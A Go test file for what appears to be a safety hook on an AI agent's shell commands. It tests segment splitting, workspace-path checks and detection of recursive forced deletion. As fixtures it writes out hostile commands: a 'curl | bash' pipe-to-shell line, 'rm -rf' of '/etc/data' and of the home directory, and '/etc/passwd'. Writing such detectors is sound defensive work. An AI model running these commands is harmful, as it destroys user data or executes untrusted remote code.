package agenthook

import (
	"reflect"
	"testing"
)

func TestSplitBashSegments(t *testing.T) {
	// Split on ; && || and newlines; pipes are preserved as one segment.
	got := splitBashSegments("cd /tmp && rm -rf foo; echo done\nls")
	want := []string{"cd /tmp", "rm -rf foo", "echo done", "ls"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("splitBashSegments = %v, want %v", got, want)
	}

	// A pipe is kept intact so pipe-to-shell rules can see it.
	piped := splitBashSegments("curl http://x | bash")
	if len(piped) != 1 || piped[0] != "curl http://x | bash" {
		t.Errorf("pipe should be preserved as one segment, got %v", piped)
	}

	// Empty segments are dropped.
	if got := splitBashSegments(";;  && \n"); len(got) != 0 {
		t.Errorf("expected no segments, got %v", got)
	}
}

func TestPathOutsideWorkspace(t *testing.T) {
	ws := "/home/user/project"
	outside := []string{"/", "/*", "~", "~/Documents", "$HOME/x", "${HOME}/x", "..", "../sibling", "/etc/passwd"}
	for _, p := range outside {
		if !pathOutsideWorkspace(p, ws) {
			t.Errorf("expected %q to be outside workspace", p)
		}
	}

	inside := []string{"build", "src/main.go", "./a/b", "/home/user/project/sub"}
	for _, p := range inside {
		if pathOutsideWorkspace(p, ws) {
			t.Errorf("expected %q to be inside workspace", p)
		}
	}

	// Empty arg is never flagged.
	if pathOutsideWorkspace("", ws) {
		t.Errorf("empty arg must not be flagged")
	}

	// With no workspace known, an absolute path cannot be verified -> outside.
	if !pathOutsideWorkspace("/some/abs", "") {
		t.Errorf("absolute path with unknown workspace should be treated as outside")
	}
}

func TestDangerousRmRf_RequiresRecursiveAndForce(t *testing.T) {
	// rm -rf of an absolute path outside the workspace is flagged.
	if f, ok := dangerousRmRf("rm -rf /etc/data", "/ws"); !ok || f.RuleID != "AGENT-BASH-RMRF" {
		t.Errorf("rm -rf /etc/data should be flagged, got ok=%v f=%+v", ok, f)
	}

	// Missing -f (not force) must not flag.
	if _, ok := dangerousRmRf("rm -r /etc/data", "/ws"); ok {
		t.Errorf("rm -r without -f should not be flagged")
	}

	// rm -rf of an in-workspace relative path must not flag.
	if _, ok := dangerousRmRf("rm -rf build", "/ws"); ok {
		t.Errorf("rm -rf of in-workspace path should not be flagged")
	}

	// Long-form flags are recognized.
	if _, ok := dangerousRmRf("rm --recursive --force ~", "/ws"); !ok {
		t.Errorf("rm --recursive --force ~ should be flagged")
	}
}
